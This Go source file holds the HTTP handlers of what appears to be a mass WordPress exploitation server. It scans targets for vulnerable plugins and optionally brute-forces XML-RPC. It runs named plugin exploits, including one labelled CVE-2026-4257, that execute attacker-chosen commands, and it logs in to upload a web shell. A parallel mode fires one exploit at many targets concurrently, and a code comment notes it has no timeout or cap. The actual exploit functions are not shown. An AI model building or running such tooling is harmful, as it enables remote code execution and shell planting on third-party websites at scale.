package main

import (
	"context"
	"encoding/json"
	"net/http"
	"sort"
	"strconv"
	"sync"
	"sync/atomic"
	"time"
)

var (
	debugChecks   atomic.Int64
	debugExploits atomic.Int64
	startedAt     = time.Now()
)

func writeJSON(w http.ResponseWriter, code int, v any) {
	w.Header().Set("Content-Type", "application/json")
	w.Header().Set("Access-Control-Allow-Origin", "*")
	w.WriteHeader(code)
	enc := json.NewEncoder(w)
	enc.SetEscapeHTML(false)
	_ = enc.Encode(v)
}

func boolOr(v *bool, def bool) bool {
	if v == nil {
		return def
	}
	return *v
}

func timeoutOf(sec int, def int) time.Duration {
	if sec <= 0 {
		sec = def
	}
	if sec > 30 {
		sec = 30
	}
	return time.Duration(sec) * time.Second
}

func decode(r *http.Request, v any) error {
	defer r.Body.Close()
	return json.NewDecoder(http.MaxBytesReader(nil, r.Body, 8<<20)).Decode(v)
}

func handleHealth(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]any{
		"status": "ok", "ts": nowStamp(), "version": "2.0.0-go",
		"uptime_s": int(time.Since(startedAt).Seconds()),
		"checks":   debugChecks.Load(), "exploits": debugExploits.Load(),
	})
}

func handleVulnPlugins(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]any{"vulnerable_plugins": VulnerablePlugins})
}

func handleCheck(w http.ResponseWriter, r *http.Request) {
	var req CheckRequest
	if err := decode(r, &req); err != nil {
		writeJSON(w, 400, map[string]string{"detail": "bad json: " + err.Error()})
		return
	}
	if req.Target == "" {
		writeJSON(w, 400, map[string]string{"detail": "target is required"})
		return
	}
	opt := CheckOptions{
		Timeout:      timeoutOf(req.Timeout, 10),
		CheckPlugins: boolOr(req.CheckPlugins, true),
		CheckCVEs:    boolOr(req.CheckCVEs, true),
		BruteXMLRPC:  req.BruteXMLRPC,
	}
	debugChecks.Add(1)
	writeJSON(w, 200, CheckOne(r.Context(), req.Target, opt))
}

func handleCheckBatch(w http.ResponseWriter, r *http.Request) {
	var req BatchRequest
	if err := decode(r, &req); err != nil {
		writeJSON(w, 400, map[string]string{"detail": "bad json"})
		return
	}
	targets := []string{}
	for _, t := range req.Targets {
		if s := trim(t); s != "" {
			targets = append(targets, s)
		}
	}
	if len(targets) == 0 {
		writeJSON(w, 400, map[string]string{"detail": "targets required"})
		return
	}
	conc := req.Concurrency
	if conc <= 0 {
		conc = 20
	}
	if conc > 500 {
		conc = 500
	}
	opt := CheckOptions{
		Timeout:      timeoutOf(req.Timeout, 10),
		CheckPlugins: boolOr(req.CheckPlugins, true),
		CheckCVEs:    boolOr(req.CheckCVEs, true),
		BruteXMLRPC:  req.BruteXMLRPC,
	}

	results := make([]CheckResult, len(targets))
	sem := make(chan struct{}, conc)
	var wg sync.WaitGroup
	ctx := r.Context()
	for i, t := range targets {
		wg.Add(1)
		go func(i int, t string) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()
			debugChecks.Add(1)
			results[i] = CheckOne(ctx, t, opt)
		}(i, t)
	}
	wg.Wait()
	writeJSON(w, 200, map[string]any{"results": results, "count": len(results)})
}

func handleScanVuln(w http.ResponseWriter, r *http.Request) {
	var req CheckRequest
	if err := decode(r, &req); err != nil {
		writeJSON(w, 400, map[string]string{"detail": "bad json"})
		return
	}
	login, _, _ := ParseTarget(req.Target)
	if login == "" {
		writeJSON(w, 400, map[string]string{"detail": "invalid target"})
		return
	}
	base := baseURL(login)
	s := nextSession()
	found := ProbeVulnerablePlugins(r.Context(), s, base, timeoutOf(req.Timeout, 8))
	hits := []CVEHit{}
	for _, k := range found {
		info := VulnerablePlugins[k]
		hits = append(hits, CVEHit{Plugin: k, Name: info.Name, CVE: info.CVE,
			Description: info.Description, ExploitEndpoint: info.ExploitEndpoint, Status: "vulnerable"})
	}
	writeJSON(w, 200, map[string]any{"target": req.Target, "base": base, "detected": found, "cves": hits})
}

func handleExploit(w http.ResponseWriter, r *http.Request) {
	var req ExploitRequest
	if err := decode(r, &req); err != nil {
		writeJSON(w, 400, map[string]string{"detail": "bad json"})
		return
	}
	debugExploits.Add(1)
	ctx := r.Context()
	base := baseURL(req.Target)
	to := 25 * time.Second

	switch req.ExploitType {
	case "tatsu":
		cmd := req.Cmd
		if cmd == "" {
			cmd = "id"
		}
		writeJSON(w, 200, ExploitTatsu(ctx, base, cmd, to))
	case "wp_automatic":
		writeJSON(w, 200, ExploitWPAutomatic(ctx, base, req.Username, req.Password, to))
	case "breeze":
		writeJSON(w, 200, ExploitBreeze(ctx, base, req.Payload, to))
	case "ccx":
		writeJSON(w, 200, ExploitCCX(ctx, base, to))
	case "contact_form_supsystic", "supsystic", "cf7":
		page := trim(req.Page)
		if page == "" {
			writeJSON(w, 200, ExploitResult{CVE: "CVE-2026-4257",
				Error: "page required: full URL of a page rendering a Supsystic form"})
			return
		}
		if len(page) < 4 || (page[:4] != "http") {
			page = join(base, page)
		}
		cmd := req.Cmd
		if cmd == "" {
			cmd = "id"
		}
		writeJSON(w, 200, ExploitSupsystic(ctx, page, cmd, to))
	case "shell_upload":
		if req.Username == "" || req.Password == "" {
			writeJSON(w, 200, ExploitResult{Error: "username and password required for shell_upload"})
			return
		}
		s := nextSession()
		if !WPLogin(ctx, s, base, req.Username, req.Password, to) {
			writeJSON(w, 200, ExploitResult{Error: "login failed"})
			return
		}
		writeJSON(w, 200, UploadShellViaPlugin(ctx, s, base, to))
	default:
		writeJSON(w, 200, ExploitResult{Error: "unknown exploit_type: " + req.ExploitType})
	}
}

func handleUploadShell(w http.ResponseWriter, r *http.Request) {
	var req ShellUploadRequest
	if err := decode(r, &req); err != nil {
		writeJSON(w, 400, map[string]string{"detail": "bad json"})
		return
	}
	base := baseURL(req.Target)
	s := nextSession()
	if !WPLogin(r.Context(), s, base, req.Username, req.Password, 25*time.Second) {
		writeJSON(w, 401, map[string]string{"detail": "login failed"})
		return
	}
	writeJSON(w, 200, UploadShellViaPlugin(r.Context(), s, base, 25*time.Second))
}

// handleParallel fires every target against one exploit type. This is the mode
// that only exists because the engine is local: no function timeout, no cap.
func handleParallel(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Targets     []string `json:"targets"`
		Type        string   `json:"exploit_type"`
		Cmd         string   `json:"cmd"`
		Payload     string   `json:"payload"`
		Page        string   `json:"page"`
		Concurrency int      `json:"concurrency"`
	}
	if err := decode(r, &req); err != nil {
		writeJSON(w, 400, map[string]string{"detail": "bad json"})
		return
	}
	conc := req.Concurrency
	if conc <= 0 {
		conc = 20
	}
	if conc > 200 {
		conc = 200
	}
	ctx := r.Context()
	type row struct {
		Target string        `json:"target"`
		Result ExploitResult `json:"result"`
	}
	rows := make([]row, len(req.Targets))
	sem := make(chan struct{}, conc)
	var wg sync.WaitGroup
	for i, t := range req.Targets {
		wg.Add(1)
		go func(i int, t string) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()
			base := baseURL(t)
			debugExploits.Add(1)
			var res ExploitResult
			switch req.Type {
			case "tatsu":
				cmd := req.Cmd
				if cmd == "" {
					cmd = "id"
				}
				res = ExploitTatsu(ctx, base, cmd, 25*time.Second)
			case "wp_automatic":
				res = ExploitWPAutomatic(ctx, base, "", "", 25*time.Second)
			case "breeze":
				res = ExploitBreeze(ctx, base, req.Payload, 25*time.Second)
			case "ccx":
				res = ExploitCCX(ctx, base, 25*time.Second)
			case "contact_form_supsystic":
				p := req.Page
				if p == "" {
					p = base + "/"
				}
				res = ExploitSupsystic(ctx, p, orDefault(req.Cmd, "id"), 25*time.Second)
			default:
				res = ExploitResult{Error: "unknown exploit_type"}
			}
			rows[i] = row{Target: t, Result: res}
		}(i, t)
	}
	wg.Wait()
	ok := 0
	for _, r := range rows {
		if r.Result.Success {
			ok++
		}
	}
	writeJSON(w, 200, map[string]any{"results": rows, "count": len(rows), "success": ok})
}

func orDefault(v, d string) string {
	if trim(v) == "" {
		return d
	}
	return v
}

func trim(s string) string {
	for len(s) > 0 && (s[0] == ' ' || s[0] == '\t' || s[0] == '\n' || s[0] == '\r') {
		s = s[1:]
	}
	for len(s) > 0 {
		c := s[len(s)-1]
		if c == ' ' || c == '\t' || c == '\n' || c == '\r' {
			s = s[:len(s)-1]
			continue
		}
		break
	}
	return s
}

// sortedKeys is used by the CLI help output.
func sortedKeys[V any](m map[string]V) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}

func withTimeout(parent context.Context, d time.Duration) (context.Context, context.CancelFunc) {
	return context.WithTimeout(parent, d)
}

var _ = strconv.Itoa
